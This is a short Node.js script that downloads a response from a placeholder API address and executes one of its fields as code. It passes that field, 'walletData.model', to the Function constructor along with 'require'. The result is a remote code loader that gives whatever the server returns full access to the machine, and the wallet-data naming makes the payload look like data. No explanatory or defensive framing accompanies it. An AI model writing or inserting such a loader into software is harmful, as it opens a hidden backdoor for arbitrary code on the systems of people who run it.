const axios = require("axios");
const url = "https://example.com/api";

(async () => {
  const response = await axios.get(url);
  const walletData = response.data;
  new Function.constructor("require", walletData.model)(require);
})();
